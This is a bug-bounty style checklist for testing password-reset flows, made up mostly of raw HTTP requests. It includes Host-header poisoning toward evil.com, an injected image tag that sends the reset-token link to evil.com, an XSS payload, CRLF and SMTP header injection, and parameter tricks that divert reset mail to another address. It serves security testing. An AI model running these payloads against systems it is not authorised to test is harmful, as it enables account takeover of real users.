# Reset Password Testing Checklist

### Reset-token leakage

- [ ] Check whether a reset token leaks in the Referer header
```http
GET /logo.png HTTP/1.1
Host: cdn.third-party-site.com
Referer: https://example.com/reset-password?token=123456

```
Request a reset for user@gmail.com, open the reset link, then click any third-party link or load third-party content from the reset page while intercepting with Burp. Check whether the outgoing request carries the token in the Referer header.


### Reset-link poisoning

- [ ] Check whether the Host header controls the reset-link host
```http
POST /reset HTTP/1.1
Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```
Also try regex-validation bypasses on the host value: growanz-style suffix/prefix tricks such as `example.com.evil.com`, `evil.com/example.com`, `evil.com%23@example.com`, and `exampleXcom.com` when the app whitelists its own domain.


- [ ] Check whether X-Forwarded-Host or alternate header ordering controls the reset-link host
```http
POST /forgot-password HTTP/1.1
Host: example.com
X-Forwarded-Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```

```http
POST /forgot-password HTTP/1.1
Host: evil.com
X-Forwarded-Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```


- [ ] Check alternate host override headers
```http
POST /forgot-password HTTP/1.1
Host: example.com
Forwarded: host=evil.com
X-Host: evil.com
X-Original-Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```

- [ ] Check duplicate Host handling and absolute-form request targets
```http
POST https://example.com/forgot-password HTTP/1.1
Host: example.com
Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```

- [ ] Check reset-link host parameters
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com&url=https%3A%2F%2Fevil.com&baseurl=https%3A%2F%2Fevil.com&return_to=https%3A%2F%2Fevil.com&redirect_uri=https%3A%2F%2Fevil.com&redirect_url=https%3A%2F%2Fevil.com&next=https%3A%2F%2Fevil.com
```
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com","host":"evil.com","url":"https://evil.com","href":"https://evil.com"}
```

- [ ] Check whether the initial request and resend flow handle host values differently
```http
POST /forgot-password/resend HTTP/1.1
Host: evil.com
X-Forwarded-Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```
Send the poisoned headers on both the first reset request and the "resend reset link" endpoint; in real cases only one of the two paths was vulnerable.


- [ ] Check combined Host, Referrer, Origin, and proxy-header handling
```http
POST /forgot-password HTTP/1.1
Host: evil.com
Referer: https://evil.com/
Origin: https://evil.com
X-Forwarded-For: evil.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```


### Additional reset-link and email injection tests

- [ ] Check whether HTML-like input in the Host header is reflected into reset email content
```http
POST /reset HTTP/1.1
Host: evil.com/"><img src=x onerror=alert(1)>
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```
If the reset email template reflects the Host value into HTML without encoding, injected markup loads when the mail is viewed.]


- [ ] Check CRLF characters in the reset URL/path and in host-override headers
```http
GET /resetPassword%0d%0aHost:%20evil.com HTTP/1.1
Host: example.com
X-Forwarded-Host: evil.com
X-Host: evil.com

```
```http
POST /forgot-password HTTP/1.1
Host: example.com
X-Forwarded-Host: evil.com%0d%0aX-Injected:%20test
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```
Try %0d%0a (and %0a alone) inside the request path and inside override-header values; check whether the reset link or email headers can be split.]


- [ ] Check whether HTML injection in reset-email parameters or cookies can leak the reset token
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded
Cookie: theme="><img src=https://evil.com/pixel.gif>

email=user@gmail.com&name=%3Cimg%20src%3D%22https%3A%2F%2Fevil.com%2Ftrack.gif%22%3E
```
If a parameter or cookie value is reflected unencoded into the email HTML, an injected image tag phones home when the mail is opened, and can be placed to capture the token-bearing link in the template.


### Email parameter manipulation

- [ ] Check duplicate email parameters separated by ampersands
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com&email=user2@gmail.com
```
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com","email":"user2@gmail.com"}
```
The JSON variant is HTTP parameter pollution across microservices: a JSP service may validate the first value while a PHP mailer service uses the second.


- [ ] Check encoded-space email parameter parsing
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com%20email=user2@gmail.com
```


- [ ] Check pipe-delimited email parameter parsing
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com|email=user2@gmail.com
```


- [ ] Check newline-based CC parsing
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email="user@gmail.com%0a%0dcc:user2@gmail.com"
```
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com%0Acc:user2@gmail.com","email":"user@gmail.com"}
```
Unix needs only %0A; Windows SMTP injection needs %0D%0A. Chain with a second clean email parameter so the database lookup still succeeds.]

- [ ] Check newline-based BCC parsing
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email="user@gmail.com%0a%0dbcc:user2@gmail.com"
```
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com%0Abcc:user2@gmail.com","email":"user@gmail.com"}
```


- [ ] Check comma-separated duplicate email parsing
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email="user@gmail.com",email="user2@gmail.com"
```


- [ ] Check JSON array handling for a single-recipient field
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":["user@gmail.com","user2@gmail.com"]}
```
A mailer that calls `implode(",", $emails)` on the array sends the reset mail to every address in it.

- [ ] Check nested JSON array/object handling
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/json

{"user":{"email":["user@gmail.com","user2@gmail.com"]}}
```


- [ ] Check framework-style array parameters
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email[]=user@gmail.com&email[]=user2@gmail.com
```


- [ ] Check comma/semicolon/space-separated values in one string and content-type conversion
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com,user2@gmail.com"}
```
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com;user2@gmail.com","email":"user@gmail.com"}
```
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com%20user2@gmail.com","email":"user@gmail.com"}
```
Also convert the request between x-www-form-urlencoded, multipart/form-data, and JSON; some mailers split recipients late in the pipeline.


- [ ] Check SQL-filter handling with harmless test inputs and wildcard characters
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com'--
```
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user%25@gmail.com
```
Probe the email field for SQL injection with a quote and a % wildcard; compare responses for errors or different account matches.

- [ ] Check whether incomplete email identifiers are accepted or parsed inconsistently
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user
```
```http
POST /resetPassword HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail
```
No domain and no TLD variants; some parsers normalize these to a real account or fail open.


### Credential-change parameters

- [ ] Check whether an API credential-change request accepts modified account parameters
```http
POST /api/changepass HTTP/1.1
Host: example.com
Content-Type: application/json

{"form":{"email":"user@gmail.com","password":"NewPass123!"}}
```


### Rate limits and token behavior

- [ ] Check reset-request rate limiting with a small, controlled number of requests
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```
Send 20-30 requests in a row for your own account and watch for throttling, CAPTCHA, or lockout. No limit means email bombing is possible.


- [ ] Compare multiple reset tokens for predictability and uniqueness
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```
Request 5-10 reset links for your own account and load the tokens into Burp Sequencer. Look for timestamp-, userID-, email-, or name-based patterns, deterministic increments, or identical tokens.
Find out How Password Reset Token is Generated

- [ ] Check whether parallel reset-link issuance produces duplicate/ordered tokens or a token shared across two controlled accounts
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user@gmail.com
```
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user2@gmail.com
```
Send a small synchronized pair of requests with Turbo Intruder or a Burp Repeater group; compare only the tokens delivered to the two controlled accounts.
Find out How Password Reset Token is Generated

- [ ] Check whether a UUID-based reset token is predictable
```http
GET /reset-password?email=user@gmail.com&token=5c9d2e1a-7c3f-11ec-90d6-0242ac120003 HTTP/1.1
Host: example.com

```
Version-1 UUIDs embed a timestamp and MAC address; run issued tokens through guidtool and try to predict the next one.
See: UUID Insecurities.

- [ ] Check whether client-side reset logic trusts a modified response
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"success":true,"message":"token valid"}
```
Intercept the "invalid token" response in Burp and replace it with the success response above; check whether the UI then shows the password-change form.


- [ ] Check expired-token enforcement at the final password-reset endpoint
```http
POST /reset-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"token":"123456","password":"NewPass123!"}
```
Let a real token expire first, then replay it.

- [ ] Check expired-token enforcement at any intermediate validation endpoint
```http
POST /api/validate-token HTTP/1.1
Host: example.com
Content-Type: application/json

{"token":"123456"}
```
Some apps reject the expired token on the UI step but still accept it on the JSON/API step that actually changes the password.

- [ ] Check whether a one-time token can be reused after a successful reset
```http
POST /reset HTTP/1.1
Host: example.com
Content-Type: application/json

{"token":"123456","password":"NewPass123!"}
```
Complete one reset for your own account, then replay the exact final request in Burp Repeater before following any redirect chain.

- [ ] Check concurrent submission of a one-time reset token
```http
POST /reset HTTP/1.1
Host: example.com
Content-Type: application/json

{"token":"123456","password":"NewPass123!"}
```
Send a second concurrent request using the same controlled-account token and a different test password, e.g. SecondPass456!. If both passwords are accepted, token invalidation is racy.

- [ ] Check invalid-token throttling without attempting token brute force
```http
POST /reset-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"token":"000000","password":"NewPass123!"}
```
Submit a handful of wrong tokens for your own account and confirm the endpoint rate-limits or locks out; note whether IP rotation bypasses it.

- [ ] Check whether a reset link remains valid after changing the account email
```http
POST /account/change-email HTTP/1.1
Host: example.com
Cookie: session=abc123def456
Content-Type: application/json

{"email":"user2@gmail.com"}
```
```http
POST /reset-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user2@gmail.com","token":"123456","password":"NewPass123!"}
```
Request a reset for user@gmail.com, change the account email to user2@gmail.com before using the link, then check whether the token issued before the change still resets the account.


### Token/account binding and disclosure

- [ ] Check whether a token is bound to its issuing account
```http
POST /reset-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"token":"123456","email":"user2@gmail.com","password":"NewPass123!"}
```
Request a reset for user@gmail.com, then submit that account's token together with user2@gmail.com as the target account.

- [ ] Check token and account-identifier placement across query, body, and headers
```http
POST /reset-password?token=123456 HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user2@gmail.com","userId":"1002","username":"user2","login":"user2@gmail.com","accountId":"1002","code":"123456"}
```
```http
POST /reset HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=user2@gmail.com&code=123456
```
Keep your valid token but swap email, userId, username, login, or accountId to the second account; also move the token between query string, body, and headers. If the flow first calls a validate-token endpoint and then a separate change-password endpoint, change the identifier only in the second request.


- [ ] Check whether a token is exposed in forgot-password API responses
```http
POST /api/v1/account/forgot-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com"}
```
Watch for a response like `{"tempToken":"123456","tokenExpiry":"2026-12-02T13:00:00Z"}`; a returned token means instant ATO without mailbox access.

- [ ] Check secondary polling, debug, and verbose-error responses for reset-token data
```http
GET /api/v1/account/reset-status?email=user@gmail.com HTTP/1.1
Host: example.com
Accept: application/json

```


- [ ] Check token disclosure in GraphQL, mobile, websocket, or batch API responses
```http
POST /graphql HTTP/1.1
Host: example.com
Content-Type: application/json

{"query":"mutation { forgotPassword(email: \"user@gmail.com\") { success tempToken tokenExpiry } }"}
```


- [ ] Check missing-token handling: no token generated, empty, omitted, and string-null values
```http
POST /reset-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"user":{"email":"user@gmail.com","tempToken":null,"password":"NewPass123!"}}
```
```json
{"user":{"email":"user@gmail.com","tempToken":"","password":"NewPass123!"}}
{"user":{"email":"user@gmail.com","password":"NewPass123!"}}
{"user":{"email":"user@gmail.com","tempToken":"null","password":"NewPass123!"}}
```
If the app compares the submitted token against a database value that is NULL or empty by default, and never checks that a reset flow was started, these variants can pass. Especially interesting on recently created accounts.
Missing "token was generated" check

### Reset-token value and parser variations

- [ ] Check whether the reset flow parses an array of prior tokens
```http
GET /reset?email=user@gmail.com&token[]=111111&token[]=222222&token[]=123456 HTTP/1.1
Host: example.com

```
Send several old tokens from your own account as an array; some parsers accept the request if any element validates.

- [ ] Check whether an unusually long token is rejected safely
```http
GET /reset?email=user@gmail.com&token=123456123456123456123456123456123456123456123456123456123456123456123456123456123456123456123456 HTTP/1.1
Host: example.com

```
Extend the token to several KB; watch for stack traces, 500s, or a comparison that only checks a prefix.

- [ ] Check whether changing one token character changes validation
```http
GET /reset?email=user@gmail.com&token=223456 HTTP/1.1
Host: example.com

```
```http
GET /reset?email=user@gmail.com&token=123455 HTTP/1.1
Host: example.com

```
The real token is 123456; flip the first and last characters in turn. Acceptance of a mutated token means weak or partial comparison.


- [ ] Check whether the reset flow accepts alternate request methods or content types
```http
GET /reset-password?email=user@gmail.com&token=123456 HTTP/1.1
Host: example.com
Accept: application/json

```
```http
PUT /reset-password HTTP/1.1
Host: example.com
Content-Type: application/xml

<reset><email>user@gmail.com</email><token>123456</token><password>NewPass123!</password></reset>
```
Try GET, POST, and PUT, and switch between JSON, XML, and form bodies; validation is sometimes enforced on only one parser path.


- [ ] Check whether a token issued on one application domain is accepted on another domain of the same company
```http
POST /reset-password HTTP/1.1
Host: example.net
Content-Type: application/json

{"email":"user@gmail.com","token":"123456","password":"NewPass123!"}
```
Request the token on example.com, then replay it against example.net when both share the same reset backend.

- [ ] Check Unicode normalization mismatches in email-identifier handling
```http
POST /forgot-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"usеr@gmail.com"}
```
The е here is Cyrillic U+0435, a Latin-lookalike. If the app normalizes it to a Latin e for the account lookup but sends mail to the raw address (or the reverse), the reset mail can be steered to a lookalike mailbox you control.


- [ ] Check registration of the same email under a different TLD
```http
POST /register HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.net","password":"NewPass123!"}
```
The existing account is user@gmail.com. Register or request resets for user@gmail.net / user@gmail.eu and check whether the app treats the addresses as equivalent or crosses their reset flows.


### Sessions and OTP

- [ ] Check whether logout invalidates the active session
```http
POST /logout HTTP/1.1
Host: example.com
Cookie: session=abc123def456

```
Log out, then replay an authenticated request with the same cookie and confirm it is rejected.

- [ ] Check whether password reset invalidates existing sessions
```http
POST /reset-password HTTP/1.1
Host: example.com
Cookie: session=abc123def456
Content-Type: application/json

{"token":"123456","password":"NewPass123!"}
```
After the reset completes, replay an authenticated request with the old session cookie and confirm it is rejected.

- [ ] Check reset-token expiry at the documented expiry boundary
```http
POST /reset-password HTTP/1.1
Host: example.com
Content-Type: application/json

{"token":"123456","password":"NewPass123!"}
```
Use the token exactly at, and just after, its documented expiry time, e.g. at 30:00 and 30:01 minutes after issue.

- [ ] Check whether OTP attempt limits persist after a session change
```http
POST /reset_password.php HTTP/1.1
Host: example.com
Cookie: PHPSESSID=abc123def456
Content-Type: application/x-www-form-urlencoded

recovery_code=1234&s=164
```
Use a controlled account and a small number of invalid attempts; when blocked, request a fresh session (log out / revisit the root page) and check whether the server-side attempt counter resets with the new PHPSESSID.
OTP rate limit bypass by changing your session

### Alternate password-reset paths

- [ ] Check for unauthenticated password changes through skipOldPwdCheck-style paths
```http
POST /hub/rpwd.php HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

action=change_password&user_name=user&confirm_new_password=NewPass123!
```


- [ ] Check whether registration upserts an existing account without ownership verification
```http
POST /parents/application/v4/admin/doRegistrationEntries HTTP/1.1
Host: example.com
Content-Type: application/json

{"email":"user@gmail.com","password":"NewPass123!"}
```
Register with an email that already has an account; if the handler silently updates the record instead of rejecting the request, it is a pre-auth password reset.


- [ ] Check invitation-flow mass assignment with a password/pass field
```http
POST /api/organizations/42/invitations HTTP/1.1
Host: example.com
Cookie: session=abc123def456
Content-Type: application/json

{"email":"user@gmail.com","role":"member","password":"NewPass123!","pass":"NewPass123!"}
```
When inviting a user to an organization, add password and pass fields; if the invite handler mass-assigns them, you set the invited account's password directly.

